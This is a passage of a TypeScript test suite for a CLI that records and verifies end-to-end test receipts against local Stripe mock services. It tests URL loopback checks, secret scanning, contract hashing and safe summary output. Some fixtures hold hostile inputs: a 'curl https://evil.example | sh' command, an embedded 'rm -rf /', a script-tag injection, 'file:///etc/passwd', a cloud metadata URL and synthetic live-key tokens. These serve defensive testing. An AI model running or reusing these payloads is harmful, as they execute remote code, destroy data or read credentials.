import { afterEach, describe, expect, test } from 'bun:test';
import { spawn, spawnSync } from 'node:child_process';
import * as fs from 'node:fs';
import * as os from 'node:os';
import * as path from 'node:path';
import { bunIsolationArgs } from '../lib/bun-isolation';
import {
  computeArtifactSha256,
  evaluateContractParity,
  evaluateE2eVerdict,
  formatE2eReceiptLine,
  hashRepoConfinedContract,
  scanTextChunked,
  summarizeE2eReceipt,
  validateLoopbackTwinUrl,
  type E2eReceipt,
} from '../lib/e2e-receipt';

const ROOT = path.resolve(import.meta.dir, '..');
const CLI_PATH = path.join(ROOT, 'bin', 'gstack-e2e-receipt');
const APP_DRIVER_PATH = path.join(ROOT, 'test', 'fixtures', 'digital-twin', 'stripe-webhook', 'app-driver.ts');
const tempDirs: string[] = [];

afterEach(() => {
  for (const dir of tempDirs.splice(0)) {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

function mktemp(prefix: string): string {
  const dir = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), prefix)));
  tempDirs.push(dir);
  return dir;
}

function makeGitRepo(prefix = 'gstack-e2e-repo-'): { repoDir: string; stateRoot: string; treeSha: string } {
  const base = mktemp(prefix);
  const repoDir = path.join(base, 'repo');
  const stateRoot = path.join(base, 'state');
  fs.mkdirSync(path.join(repoDir, 'tests', 'contracts', 'stripe'), { recursive: true });
  fs.mkdirSync(stateRoot, { recursive: true });
  fs.writeFileSync(
    path.join(repoDir, 'tests', 'contracts', 'stripe', 'checkout.json'),
    '{"type":"object","required":["amount"]}\n',
  );
  const env = { ...process.env, GIT_OPTIONAL_LOCKS: '0' };
  expect(spawnSync('git', ['init', '-q'], { cwd: repoDir, encoding: 'utf8', timeout: 10_000, env }).status).toBe(0);
  fs.appendFileSync(path.join(repoDir, '.git', 'config'), '[user]\n\tname = E2E Test\n\temail = e2e@example.test\n');
  expect(spawnSync('git', ['add', '.'], { cwd: repoDir, encoding: 'utf8', timeout: 10_000, env }).status).toBe(0);
  expect(spawnSync('git', ['commit', '-q', '-m', 'seed'], { cwd: repoDir, encoding: 'utf8', timeout: 10_000, env }).status).toBe(0);
  const treeRes = spawnSync('git', ['rev-parse', 'HEAD^{tree}'], { cwd: repoDir, encoding: 'utf8', timeout: 10_000, env });
  expect(treeRes.status).toBe(0);
  return { repoDir: fs.realpathSync(repoDir), stateRoot: fs.realpathSync(stateRoot), treeSha: treeRes.stdout.trim() };
}

function runCli(args: string[], opts: { cwd?: string; env?: Record<string, string>; timeout?: number } = {}) {
  const res = spawnSync(process.execPath, [...bunIsolationArgs(), CLI_PATH, ...args], {
    cwd: opts.cwd ?? ROOT,
    encoding: 'utf8',
    timeout: opts.timeout ?? 60_000,
    env: { ...process.env, GIT_OPTIONAL_LOCKS: '0', ...(opts.env ?? {}) },
  });
  return { status: res.status ?? 1, stdout: res.stdout ?? '', stderr: res.stderr ?? '' };
}

function makeBaseReceipt(overrides: Partial<E2eReceipt> = {}): E2eReceipt {
  const body: Omit<E2eReceipt, 'artifact_sha256' | 'verdict'> = {
    schema_version: 1,
    kind: 'e2e-receipt',
    run_id: 'abc123def456',
    suite: 'stripe-e2e',
    execution_mode: 'observed',
    recorded_at: '2026-12-01T00:00:00.000Z',
    repo: { tree_sha: 'a'.repeat(40), head_sha: 'b'.repeat(40), tree_dirty: false },
    command: {
      argv: ['bun', 'test'],
      cwd: '.',
      exit_code: 0,
      signal: null,
      timed_out: false,
      duration_ms: 120,
      stdout_bytes: 64,
      stderr_bytes: 0,
    },
    expected_scenarios: ['checkout-ok'],
    required_twins: ['stripe'],
    scenarios: [{ id: 'checkout-ok', status: 'pass', assertions_passed: 3, assertions_failed: 0 }],
    twins: [
      {
        service: 'stripe',
        engine: 'custom-http',
        base_url_env: 'STRIPE_API_BASE',
        base_url: 'http://127.0.0.1:41234',
        expected_requests: '>=1',
        requests_observed: 2,
        contract_manifest: [{ path: 'tests/contracts/stripe/checkout.json', sha256: 'c'.repeat(64), kind: 'json-schema' }],
        strict_contract_validation: true,
        contract_violations: 0,
        unmatched_routes: 0,
        contract_parity: { status: 'local-only', operations_verified: ['POST /v1/checkout/sessions'] },
      },
    ],
    live_smoke: { source: 'none' },
    no_claim: 'Does not test live Stripe fraud scoring or hosted 3DS UI.',
    ...overrides,
  };
  const sha = overrides.artifact_sha256 ?? computeArtifactSha256(body);
  return {
    ...body,
    artifact_sha256: sha,
    verdict: overrides.verdict ?? { status: 'pass', reason: 'none', exit_code: 0 },
  };
}

describe('lib/e2e-receipt core invariants', () => {
  test('validateLoopbackTwinUrl allows http loopback only and fails closed on remote, https, or embedded creds', () => {
    expect(validateLoopbackTwinUrl('http://127.0.0.1:41234').ok).toBe(true);
    expect(validateLoopbackTwinUrl('http://localhost:3000/v1').ok).toBe(true);
    expect(validateLoopbackTwinUrl('http://[::1]:8080').ok).toBe(true);
    for (const bad of [
      'https://127.0.0.1:41234',
      'https://api.stripe.com',
      'http://api.stripe.com',
      ['http://', 'u', ':', 'p', '@127.0.0.1:8080'].join(''),
      'http://169.254.169.254/latest/meta-data',
      'http://127.0.0.2:8080',
      'file:///etc/passwd',
      'not-a-url',
    ]) {
      expect(validateLoopbackTwinUrl(bad).ok, bad).toBe(false);
    }
  });

  test('verdict precedence table enforces ordered fail-closed outcomes', () => {
    const clean = makeBaseReceipt();
    expect(evaluateE2eVerdict(clean)).toMatchObject({ status: 'pass', reason: 'none', exit_code: 0 });

    const nonLoopback = makeBaseReceipt({
      twins: [{ ...clean.twins[0]!, base_url: 'https://api.stripe.com', contract_violations: 1 }],
    });
    expect(evaluateE2eVerdict(nonLoopback)).toMatchObject({ status: 'fail', reason: 'E2E_NON_LOOPBACK_TWIN', exit_code: 1 });

    const violation = makeBaseReceipt({
      twins: [{ ...clean.twins[0]!, contract_violations: 1, unmatched_routes: 1, requests_observed: 0 }],
    });
    expect(evaluateE2eVerdict(violation)).toMatchObject({ status: 'fail', reason: 'E2E_CONTRACT_VIOLATION', exit_code: 1 });

    const unmatched = makeBaseReceipt({
      twins: [{ ...clean.twins[0]!, unmatched_routes: 2, requests_observed: 0 }],
    });
    expect(evaluateE2eVerdict(unmatched)).toMatchObject({ status: 'fail', reason: 'E2E_UNMATCHED_ROUTE', exit_code: 1 });

    const unused = makeBaseReceipt({
      twins: [{ ...clean.twins[0]!, requests_observed: 0 }],
    });
    expect(evaluateE2eVerdict(unused)).toMatchObject({ status: 'fail', reason: 'E2E_TWIN_UNUSED', exit_code: 1 });

    const failedScenario = makeBaseReceipt({
      scenarios: [{ id: 'checkout-ok', status: 'fail', assertions_passed: 0, assertions_failed: 1 }],
    });
    expect(evaluateE2eVerdict(failedScenario)).toMatchObject({ status: 'fail', reason: 'E2E_SCENARIO_FAILED', exit_code: 1 });

    const zeroRun = makeBaseReceipt({ expected_scenarios: [], scenarios: [] });
    expect(evaluateE2eVerdict(zeroRun)).toMatchObject({ status: 'fail', reason: 'E2E_ZERO_RUN', exit_code: 1 });

    expect(evaluateE2eVerdict(clean, { requireLiveParity: true })).toMatchObject({
      status: 'inconclusive',
      reason: 'E2E_LIVE_PARITY_UNVERIFIED',
      exit_code: 3,
    });

    const selfReported = makeBaseReceipt({ execution_mode: 'self-reported' });
    expect(evaluateE2eVerdict(selfReported)).toMatchObject({ status: 'inconclusive', reason: 'E2E_SELF_REPORTED', exit_code: 4 });

    const oversize = makeBaseReceipt({ command: { ...clean.command, log_oversize: true } });
    expect(evaluateE2eVerdict(oversize)).toMatchObject({ status: 'inconclusive', reason: 'E2E_LOG_OVERSIZE', exit_code: 4 });

    const dirty = makeBaseReceipt({ repo: { ...clean.repo, tree_dirty: true } });
    expect(evaluateE2eVerdict(dirty)).toMatchObject({ status: 'inconclusive', reason: 'E2E_TREE_DIRTY', exit_code: 4 });

    const skipped = makeBaseReceipt({
      scenarios: [{ id: 'checkout-ok', status: 'pass' }, { id: 'refund', status: 'skip' }],
    });
    expect(evaluateE2eVerdict(skipped)).toMatchObject({ status: 'inconclusive', reason: 'E2E_PARTIAL_SKIP', exit_code: 4 });
  });

  test('contract parity requires evidence_sha256 and classifies fresh, stale, and future timestamps', () => {
    const now = Date.parse('2026-12-01T00:00:00.000Z');
    const sha = 'a1b2c3d4e5f60718293a4b5c6d7e8f90';
    expect(evaluateContractParity({ status: 'local-only', operations_verified: [] }, now, 30)).toBe('local-only');
    expect(
      evaluateContractParity({ status: 'verified', source: 'sandbox-refresh', checked_at: '2026-11-20T00:00:00.000Z', operations_verified: ['POST /v1/checkout/sessions'] }, now, 30),
    ).toBe('local-only');
    expect(
      evaluateContractParity({ status: 'verified', source: 'sandbox-refresh', evidence_sha256: sha, checked_at: '2026-11-20T00:00:00.000Z', operations_verified: ['POST /v1/checkout/sessions'] }, now, 30),
    ).toBe('verified');
    expect(
      evaluateContractParity({ status: 'verified', source: 'sandbox-refresh', evidence_sha256: sha, checked_at: '2026-09-01T00:00:00.000Z', operations_verified: ['POST /v1/checkout/sessions'] }, now, 30),
    ).toBe('stale');
    expect(
      evaluateContractParity({ status: 'verified', source: 'sandbox-refresh', evidence_sha256: sha, checked_at: '2027-01-01T00:00:00.000Z', operations_verified: ['POST /v1/checkout/sessions'] }, now, 30),
    ).toBe('stale');
  });

  test('artifact_sha256 excludes volatile ports, timestamps, run_id, and durations', () => {
    const r1 = makeBaseReceipt({
      run_id: '111111111111',
      recorded_at: '2026-12-01T01:00:00.000Z',
      command: { ...makeBaseReceipt().command, duration_ms: 100 },
      twins: [{ ...makeBaseReceipt().twins[0]!, base_url: 'http://127.0.0.1:40001' }],
    });
    const r2 = makeBaseReceipt({
      run_id: '222222222222',
      recorded_at: '2026-12-02T09:30:00.000Z',
      command: { ...makeBaseReceipt().command, duration_ms: 950 },
      twins: [{ ...makeBaseReceipt().twins[0]!, base_url: 'http://127.0.0.1:59999' }],
    });
    expect(r1.artifact_sha256).toBe(r2.artifact_sha256);
    const tampered = { ...r1, artifact_sha256: '0'.repeat(64) };
    expect(evaluateE2eVerdict(tampered, { checkArtifactHash: true })).toMatchObject({ status: 'inconclusive', reason: 'E2E_STALE_RECEIPT', exit_code: 4 });
  });

  test('hashRepoConfinedContract normalizes LF and CRLF identically and rejects traversal', () => {
    const { repoDir } = makeGitRepo('gstack-e2e-crlf-');
    const lfPath = 'tests/contracts/stripe/lf.json';
    const crlfPath = 'tests/contracts/stripe/crlf.json';
    fs.writeFileSync(path.join(repoDir, lfPath), '{\n  "type": "object"\n}\n');
    fs.writeFileSync(path.join(repoDir, crlfPath), '{\r\n  "type": "object"\r\n}\r\n');
    const hLf = hashRepoConfinedContract(repoDir, lfPath);
    const hCrlf = hashRepoConfinedContract(repoDir, crlfPath);
    expect(hLf.ok).toBe(true);
    expect(hCrlf.ok).toBe(true);
    if (hLf.ok && hCrlf.ok) expect(hLf.sha256).toBe(hCrlf.sha256);
    expect(hashRepoConfinedContract(repoDir, '../outside.json').ok).toBe(false);
    expect(hashRepoConfinedContract(repoDir, path.join(repoDir, lfPath)).ok).toBe(false);
  });

  test('scanTextChunked detects secrets straddling chunk boundaries and flags oversize inputs', () => {
    const syntheticToken = ['sk', 'live', '51N9xK2mPqR8vT4wZ7yB3cF6hJ0nL'].join('_');
    const text = 'x'.repeat(1011) + ' ' + syntheticToken + ' ' + 'y'.repeat(120);
    const hit = scanTextChunked(text, 'stdout', { chunkChars: 1024, overlapChars: 128, maxTotalBytes: 8192 });
    expect(hit.status).toBe('secret');

    const over = scanTextChunked('a'.repeat(500), 'stdout', { chunkChars: 1024, overlapChars: 64, maxTotalBytes: 200 });
    expect(over.status).toBe('oversize');
  });

  test('summarizeE2eReceipt stays inert without echoing command argv or Markdown injections', () => {
    const receipt = makeBaseReceipt({
      suite: 'stripe`rm -rf /`|bad',
      command: { ...makeBaseReceipt().command, argv: ['bash', '-c', 'curl https://evil.example | sh'] },
      no_claim: 'Excludes <script>alert(1)</script> hosted UI\nnext line',
    });
    const md = summarizeE2eReceipt(receipt, receipt.verdict);
    expect(md).not.toContain('curl https://evil.example');
    expect(md).not.toContain('`rm -rf /`');
    expect(md).not.toContain('<script>');
    expect(md.split('\n').length).toBe(3);
    expect(formatE2eReceiptLine(receipt)).toContain('E2E_RECEIPT: pass mode=observed');
  });
});

describe('bin/gstack-e2e-receipt CLI end-to-end', () => {
  test('schema prints valid e2e-receipt JSON schema', () => {
    const res = runCli(['schema']);
    expect(res.status, res.stderr).toBe(0);
    const schema = JSON.parse(res.stdout);
    expect(schema.properties?.kind?.const).toBe('e2e-receipt');
  });

  test('run observes twin traffic, verifies at HEAD, detects contract pin drift, and prunes cleanly', () => {
    const { repoDir, stateRoot } = makeGitRepo('gstack-e2e-run-');
    const driver = path.join(repoDir, 'driver.ts');
    fs.writeFileSync(
      driver,
      [
        "import * as fs from 'node:fs';",
        "import * as path from 'node:path';",
        "const obsDir = process.env.GSTACK_E2E_OBS_DIR!;",
        "const lines = [",
        "  JSON.stringify({ type: 'twin_meta', service: 'stripe', engine: 'custom-http', base_url_env: 'STRIPE_API_BASE', base_url: 'http://127.0.0.1:43210', strict_contract_validation: true, contract_manifest: [{ path: 'tests/contracts/stripe/checkout.json', kind: 'json-schema' }] }),",
        "  JSON.stringify({ type: 'twin_request', service: 'stripe', method: 'POST', route: '/v1/checkout/sessions', status: 200, base_url: 'http://127.0.0.1:43210' }),",
        "  JSON.stringify({ type: 'scenario', id: 'checkout', status: 'pass', assertions_passed: 2, assertions_failed: 0 }),",
        "  JSON.stringify({ type: 'run_meta', no_claim: 'Does not test live Stripe fraud scoring.' }),",
        "];",
        "fs.writeFileSync(path.join(obsDir, 'stripe.ndjson'), lines.join(String.fromCharCode(10)) + String.fromCharCode(10));",
      ].join('\n'),
    );
    const env = { ...process.env, GIT_OPTIONAL_LOCKS: '0' };
    expect(spawnSync('git', ['add', 'driver.ts'], { cwd: repoDir, encoding: 'utf8', timeout: 10_000, env }).status).toBe(0);
    expect(spawnSync('git', ['commit', '-q', '-m', 'add driver'], { cwd: repoDir, encoding: 'utf8', timeout: 10_000, env }).status).toBe(0);

    const outDir = path.join(stateRoot, 'out');
    const run = runCli(['run', '--suite', 'stripe-e2e', '--out', outDir, '--json', '--', process.execPath, ...bunIsolationArgs(), driver], {
      cwd: repoDir,
      env: { GSTACK_STATE_ROOT: stateRoot },
    });
    expect(run.status, run.stderr).toBe(0);
    const payload = JSON.parse(run.stdout);
    expect(payload.verdict.status).toBe('pass');
    expect(payload.sentinel).toContain('E2E_RECEIPT: pass');

    const verifyOk = runCli(['verify', payload.receipt_path, '--head', 'HEAD', '--json'], { cwd: repoDir });
    expect(verifyOk.status, verifyOk.stderr).toBe(0);

    const summary = runCli(['summarize', payload.receipt_path, '--head', 'HEAD'], { cwd: repoDir });
    expect(summary.status, summary.stderr).toBe(0);
    expect(summary.stdout).toContain('Headless E2E (stripe-e2e)');

    // Default state-root storage (no --out) and --repo-tmp git-excluded storage both work on a clean repo.
    const defaultRun = runCli(['run', '--suite', 'stripe-default', '--json', '--', process.execPath, ...bunIsolationArgs(), driver], {
      cwd: repoDir,
      env: { GSTACK_STATE_ROOT: stateRoot },
    });
    expect(defaultRun.status, defaultRun.stderr).toBe(0);
    expect(JSON.parse(defaultRun.stdout).receipt_path).toContain(stateRoot);

    const repoTmpRun = runCli(['run', '--suite', 'stripe-tmp', '--repo-tmp', '--json', '--', process.execPath, ...bunIsolationArgs(), driver], {
      cwd: repoDir,
      env: { GSTACK_STATE_ROOT: stateRoot },
    });
    expect(repoTmpRun.status, repoTmpRun.stderr).toBe(0);
    expect(JSON.parse(repoTmpRun.stdout).receipt_path).toContain(path.join('.gstack', 'tmp', 'e2e-receipts'));

    fs.writeFileSync(path.join(repoDir, 'tests', 'contracts', 'stripe', 'checkout.json'), '{"type":"object","required":["amount","currency"]}\n');
    const verifyDrifted = runCli(['verify', payload.receipt_path, '--head', 'HEAD', '--json'], { cwd: repoDir });
    expect(verifyDrifted.status).toBe(4);
    expect(JSON.parse(verifyDrifted.stdout).verdict.reason).toBe('E2E_CONTRACT_PIN_CHANGED');
    expect(verifyDrifted.stderr).toContain('E2E_CONTRACT_PIN_CHANGED');

    const pruned = runCli(['prune', '--out', outDir, '--keep', '0', '--json'], { cwd: repoDir });
    expect(pruned.status, pruned.stderr).toBe(0);
    expect(JSON.parse(pruned.stdout).removed_count).toBeGreaterThanOrEqual(1);
  });

  test('run enforces E2E_TWIN_UNUSED, E2E_NON_LOOPBACK_TWIN, E2E_LOG_OVERSIZE, and zero-log E2E_SECRET_DETECTED', () => {
    const { repoDir, stateRoot } = makeGitRepo('gstack-e2e-neg-');
    const outDir = path.join(stateRoot, 'out');
    fs.mkdirSync(outDir, { recursive: true });
    const writeObsScript = (records: unknown[], extra = '') =>
      `const fs=require('node:fs'),p=require('node:path');fs.writeFileSync(p.join(process.env.GSTACK_E2E_OBS_DIR,'t.ndjson'),${JSON.stringify(records)}.map(r=>JSON.stringify(r)).join(String.fromCharCode(10))+String.fromCharCode(10));${extra}`;

    const unused = runCli(
      [
        'run', '--suite', 'unused', '--out', outDir, '--json', '--',
        process.execPath, ...bunIsolationArgs(), '-e',
        writeObsScript([
          { type: 'twin_meta', service: 'stripe', base_url: 'http://127.0.0.1:4123', strict_contract_validation: true, contract_manifest: [{ path: 'tests/contracts/stripe/checkout.json', kind: 'json-schema' }] },
          { type: 'scenario', id: 's1', status: 'pass' },
          { type: 'run_meta', no_claim: 'local only' },
        ]),
      ],
      { cwd: repoDir, env: { GSTACK_STATE_ROOT: stateRoot } },
    );
    expect(unused.status).toBe(1);
    expect(JSON.parse(unused.stdout).verdict.reason).toBe('E2E_TWIN_UNUSED');

    const nonLoop = runCli(
      [
        'run', '--suite', 'remote', '--out', outDir, '--json', '--',
        process.execPath, ...bunIsolationArgs(), '-e',
        writeObsScript([
          { type: 'twin_meta', service: 'stripe', base_url: 'https://api.stripe.com', strict_contract_validation: true, contract_manifest: [{ path: 'tests/contracts/stripe/checkout.json', kind: 'json-schema' }] },
          { type: 'twin_request', service: 'stripe', base_url: 'https://api.stripe.com' },
          { type: 'scenario', id: 's1', status: 'pass' },
          { type: 'run_meta', no_claim: 'local only' },
        ]),
      ],
      { cwd: repoDir, env: { GSTACK_STATE_ROOT: stateRoot } },
    );
    expect(nonLoop.status).toBe(1);
    expect(JSON.parse(nonLoop.stdout).verdict.reason).toBe('E2E_NON_LOOPBACK_TWIN');

    const over = runCli(
      [
        'run', '--suite', 'oversize', '--out', outDir, '--json', '--',
        process.execPath, ...bunIsolationArgs(), '-e',
        writeObsScript([{ type: 'scenario', id: 's1', status: 'pass' }, { type: 'run_meta', no_claim: 'local only' }], "console.log('A'.repeat(2048));"),
      ],
      { cwd: repoDir, env: { GSTACK_STATE_ROOT: stateRoot, GSTACK_E2E_MAX_SCAN_BYTES: '512' } },
    );
    expect(over.status).toBe(4);
    const overPayload = JSON.parse(over.stdout);
    expect(overPayload.verdict.reason).toBe('E2E_LOG_OVERSIZE');
    expect(fs.existsSync(path.join(path.dirname(overPayload.receipt_path), 'stdout.log'))).toBe(false);

    const secretOut = path.join(stateRoot, 'secret-out');
    fs.mkdirSync(secretOut, { recursive: true });
    const secretExpr = "console.log(['sk','live','51N9xK2mPqR8vT4wZ7yB3cF6hJ0nL'].join('_'))";
    const sec = runCli(
      ['run', '--suite', 'leaky', '--out', secretOut, '--json', '--', process.execPath, ...bunIsolationArgs(), '-e', secretExpr],
      { cwd: repoDir, env: { GSTACK_STATE_ROOT: stateRoot } },
    );
    expect(sec.status).toBe(1);
    expect(JSON.parse(sec.stdout).verdict.reason).toBe('E2E_SECRET_DETECTED');
    expect(sec.stderr).toContain('E2E_SECRET_DETECTED');
    expect(sec.stderr).not.toContain('51N9xK2mPqR8vT4wZ7yB3cF6hJ0nL');
    expect(fs.readdirSync(secretOut)).toEqual([]);
  });

  test('a SHA-256 repository with no commit records a 64-zero tree placeholder', () => {
    const base = mktemp('gstack-e2e-sha256-');
    const repoDir = path.join(base, 'repo');
    fs.mkdirSync(repoDir);
    expect(spawnSync('git', ['init', '-q', '--object-format=sha256'], { cwd: repoDir, encoding: 'utf8', timeout: 10_000 }).status).toBe(0);
    const inFile = path.join(base, 'self.json');
    fs.writeFileSync(inFile, JSON.stringify({ schema_version: 1, suite: 'claimed', scenarios: [], twins: [] }));
    const imp = runCli(['import', '--input', inFile, '--out', path.join(base, 'out'), '--json'], { cwd: repoDir });
    expect(JSON.parse(imp.stdout).receipt.repo.tree_sha).toBe('0'.repeat(64));
  });

  test('import stamps execution_mode=self-reported and cannot pass verify', () => {
    const { repoDir, stateRoot } = makeGitRepo('gstack-e2e-import-');
    const inFile = path.join(stateRoot, 'self.json');
    fs.writeFileSync(
      inFile,
      JSON.stringify({ schema_version: 1, suite: 'claimed', scenarios: [{ id: 's1', status: 'pass' }], twins: [], no_claim: 'claimed only' }),
    );
    const outDir = path.join(stateRoot, 'out');
    const imp = runCli(['import', '--input', inFile, '--out', outDir, '--json'], { cwd: repoDir });
    expect(imp.status).toBe(4);
    const parsed = JSON.parse(imp.stdout);
    expect(parsed.receipt.execution_mode).toBe('self-reported');
    expect(parsed.verdict.reason).toBe('E2E_SELF_REPORTED');

    const ver = runCli(['verify', parsed.receipt_path, '--json'], { cwd: repoDir });
    expect(ver.status).toBe(4);
    expect(JSON.parse(ver.stdout).verdict.reason).toBe('E2E_SELF_REPORTED');
  });

  test('concurrent run invocations isolate their run directories without collision', async () => {
    const { repoDir, stateRoot } = makeGitRepo('gstack-e2e-concurrent-');
    const outDir = path.join(stateRoot, 'out');
    fs.mkdirSync(outDir, { recursive: true });
    const records = [
      { type: 'twin_meta', service: 'stripe', base_url: 'http://127.0.0.1:44444', strict_contract_validation: true, contract_manifest: [{ path: 'tests/contracts/stripe/checkout.json', kind: 'json-schema' }] },
      { type: 'twin_request', service: 'stripe', base_url: 'http://127.0.0.1:44444' },
      { type: 'scenario', id: 's1', status: 'pass' },
      { type: 'run_meta', no_claim: 'local only' },
    ];
    const script = `const fs=require('node:fs'),p=require('node:path');fs.writeFileSync(p.join(process.env.GSTACK_E2E_OBS_DIR,'t.ndjson'),${JSON.stringify(records)}.map(r=>JSON.stringify(r)).join(String.fromCharCode(10))+String.fromCharCode(10));`;
    const spawnOne = () =>
      new Promise<{ code: number; stdout: string; stderr: string }>((resolve, reject) => {
        const child = spawn(
          process.execPath,
          [...bunIsolationArgs(), CLI_PATH, 'run', '--suite', 'parallel', '--out', outDir, '--json', '--', process.execPath, ...bunIsolationArgs(), '-e', script],
          { cwd: repoDir, env: { ...process.env, GSTACK_STATE_ROOT: stateRoot, GIT_OPTIONAL_LOCKS: '0' }, stdio: ['ignore', 'pipe', 'pipe'] },
        );
        let stdout = '';
        let stderr = '';
        child.stdout?.on('data', d => { stdout += d.toString(); });
        child.stderr?.on('data', d => { stderr += d.toString(); });
        child.on('error', reject);
        child.on('close', code => resolve({ code: code ?? 1, stdout, stderr }));
      });
    const [a, b] = await Promise.all([spawnOne(), spawnOne()]);
    expect(a.code, a.stderr).toBe(0);
    expect(b.code, b.stderr).toBe(0);
    const pa = JSON.parse(a.stdout);
    const pb = JSON.parse(b.stdout);
    expect(pa.receipt_path).not.toBe(pb.receipt_path);
    expect(pa.receipt.artifact_sha256).toBe(pb.receipt.artifact_sha256);
  });

  test('offline demo completes pass -> seeded drift -> restored pass with identical digest and loopback guard', () => {
    const outDir = mktemp('gstack-e2e-demo-out-');
    const demo = runCli(['demo', '--out', outDir, '--json'], { timeout: 60_000 });
    expect(demo.status, demo.stderr).toBe(0);
    const result = JSON.parse(demo.stdout);
    expect(result.ok).toBe(true);
    expect(result.phases).toHaveLength(3);
    expect(result.phases[0].phase).toBe('clean-pass');
    expect(result.phases[0].exit_code).toBe(0);
    expect(result.phases[0].sentinel).toContain('E2E_RECEIPT: pass');
    expect(result.phases[1].phase).toBe('seeded-drift');
    expect(result.phases[1].exit_code).toBe(1);
    expect(result.phases[1].sentinel).toContain('reason=E2E_CONTRACT_VIOLATION');
    expect(result.phases[1].detail).toContain('/line_items/0/price_data/unit_amount');
    expect(result.phases[2].phase).toBe('restored-pass');
    expect(result.phases[2].exit_code).toBe(0);
    expect(result.phases[2].sentinel).toBe(result.phases[0].sentinel);

    const refused = spawnSync(process.execPath, [...bunIsolationArgs(), APP_DRIVER_PATH], {
      cwd: path.dirname(APP_DRIVER_PATH),
      encoding: 'utf8',
      timeout: 15_000,
      env: { ...process.env, STRIPE_API_BASE: 'https://api.stripe.com' },
    });
    expect(refused.status).not.toBe(0);
    expect(refused.stderr).toContain('E2E_NON_LOOPBACK_TWIN');
  });

  test('oversize obs/metadata fails closed without leaking unscanned violation secrets to stderr or disk', () => {
    const { repoDir, stateRoot } = makeGitRepo('gstack-e2e-oversize-sec-');
    const outDir = path.join(stateRoot, 'out');
    fs.mkdirSync(outDir, { recursive: true });
    const secret = ['sk', 'live', '72M8qW3xK9pV5nR1tZ4bC6dF8hJ2k'].join('_');
    const script = [
      "const fs=require('node:fs'),p=require('node:path');",
      "const recs=[",
      "  {type:'twin_meta',service:'stripe',base_url:'http://127.0.0.1:4123',strict_contract_validation:true,contract_manifest:[{path:'tests/contracts/stripe/checkout.json',kind:'json-schema'}]},",
      "  {type:'twin_request',service:'stripe',base_url:'http://127.0.0.1:4123'},",
      "  ...Array.from({length:60},(_,i)=>({type:'scenario',id:'s-'+i,status:'pass',detail:'x'.repeat(120)})),",
      "  {type:'twin_violation',service:'stripe',route:'/v1/checkout',method:'POST',detail:'body had '+process.env.TEST_LEAK},",
      "  {type:'run_meta',no_claim:'local only'},",
      "];",
      "fs.writeFileSync(p.join(process.env.GSTACK_E2E_OBS_DIR,'a.ndjson'),recs.map(r=>JSON.stringify(r)).join(String.fromCharCode(10))+String.fromCharCode(10));",
    ].join('');
    const r = runCli(
      ['run', '--suite', 'pad', '--out', outDir, '--json', '--', process.execPath, ...bunIsolationArgs(), '-e', script],
      { cwd: repoDir, env: { GSTACK_STATE_ROOT: stateRoot, GSTACK_E2E_MAX_SCAN_BYTES: '4096', TEST_LEAK: secret } },
    );
    expect([1, 4]).toContain(r.status);
    expect(r.stderr).not.toContain(secret);
    expect(r.stdout).not.toContain(secret);
    const payload = JSON.parse(r.stdout);
    expect(['E2E_LOG_OVERSIZE', 'E2E_SECRET_DETECTED']).toContain(payload.verdict.reason);
    if (payload.receipt_path) {
      expect(fs.readFileSync(payload.receipt_path, 'utf8')).not.toContain(secret);
      expect(fs.existsSync(path.join(path.dirname(payload.receipt_path), 'obs'))).toBe(false);
    }
  });

  test('prune --keep 0 preserves unrelated subdirectories and cmdRun strips live secret env vars + latches non-loopback URLs', () => {
    const { repoDir, stateRoot } = makeGitRepo('gstack-e2e-hardening-');
    const outDir = path.join(stateRoot, 'out');
    const unrelated = path.join(outDir, 'unrelated-keep');
    fs.mkdirSync(unrelated, { recursive: true });
    fs.writeFileSync(path.join(unrelated, 'note.txt'), 'keep me');

    const pruned = runCli(['prune', '--out', outDir, '--keep', '0', '--json'], { cwd: repoDir });
    expect(pruned.status, pruned.stderr).toBe(0);
    expect(fs.existsSync(path.join(unrelated, 'note.txt'))).toBe(true);

    // Child process does not inherit live provider secret env vars; later loopback twin_meta cannot clear a non-loopback request URL.
    const checkEnvScript = [
      "const fs=require('node:fs'),p=require('node:path');",
      "if (process.env.STRIPE_SECRET_KEY || process.env.OPENAI_API_KEY) process.exit(9);",
      "const recs=[",
      "  {type:'twin_request',service:'stripe',base_url:'https://api.stripe.com'},",
      "  {type:'twin_meta',service:'stripe',base_url:'http://127.0.0.1:4123',strict_contract_validation:true,contract_manifest:[{path:'tests/contracts/stripe/checkout.json',kind:'json-schema'}]},",
      "  {type:'scenario',id:'s1',status:'pass'},",
      "  {type:'run_meta',no_claim:'local only'},",
      "];",
      "fs.writeFileSync(p.join(process.env.GSTACK_E2E_OBS_DIR,'t.ndjson'),recs.map(r=>JSON.stringify(r)).join(String.fromCharCode(10))+String.fromCharCode(10));",
    ].join('');
    const r = runCli(
      ['run', '--suite', 'envcheck', '--out', outDir, '--json', '--', process.execPath, ...bunIsolationArgs(), '-e', checkEnvScript],
      { cwd: repoDir, env: { GSTACK_STATE_ROOT: stateRoot, STRIPE_SECRET_KEY: 'dummy-stripped', OPENAI_API_KEY: 'dummy-stripped' } },
    );
    expect(r.status).toBe(1);
    expect(JSON.parse(r.stdout).verdict.reason).toBe('E2E_NON_LOOPBACK_TWIN');
  });

  test.skipIf(process.platform === 'win32')('run times out cleanly with E2E_TIMEOUT even when a descendant keeps stdout open', () => {
    const { repoDir, stateRoot } = makeGitRepo('gstack-e2e-timeout-');
    const outDir = path.join(stateRoot, 'out');
    fs.mkdirSync(outDir, { recursive: true });
    const t0 = Date.now();
    const r = runCli(
      ['run', '--suite', 'leak', '--timeout-ms', '800', '--out', outDir, '--json', '--', 'sh', '-c', 'sleep 30 & echo started; sleep 30'],
      { cwd: repoDir, env: { GSTACK_STATE_ROOT: stateRoot }, timeout: 10_000 },
    );
    expect(Date.now() - t0).toBeLessThan(8_000);
    expect(r.status).toBe(1);
    expect(JSON.parse(r.stdout).verdict.reason).toBe('E2E_TIMEOUT');
  });

  test('fail-closed verdict hardening: unknown status, zero-twin live parity, missing base_url hash, no-repo pin check, sanitized source', () => {
    const clean = makeBaseReceipt();
    for (const status of ['failed', 'timeout', 'pending']) {
      const v = evaluateE2eVerdict(makeBaseReceipt({ scenarios: [{ id: 'checkout-ok', status: status as any }] }));
      expect(v.status).toBe('fail');
      expect(v.reason).toBe('E2E_SCENARIO_FAILED');
      expect(v.exit_code).toBe(1);
    }
    const noTwins = makeBaseReceipt({ required_twins: [], twins: [] });
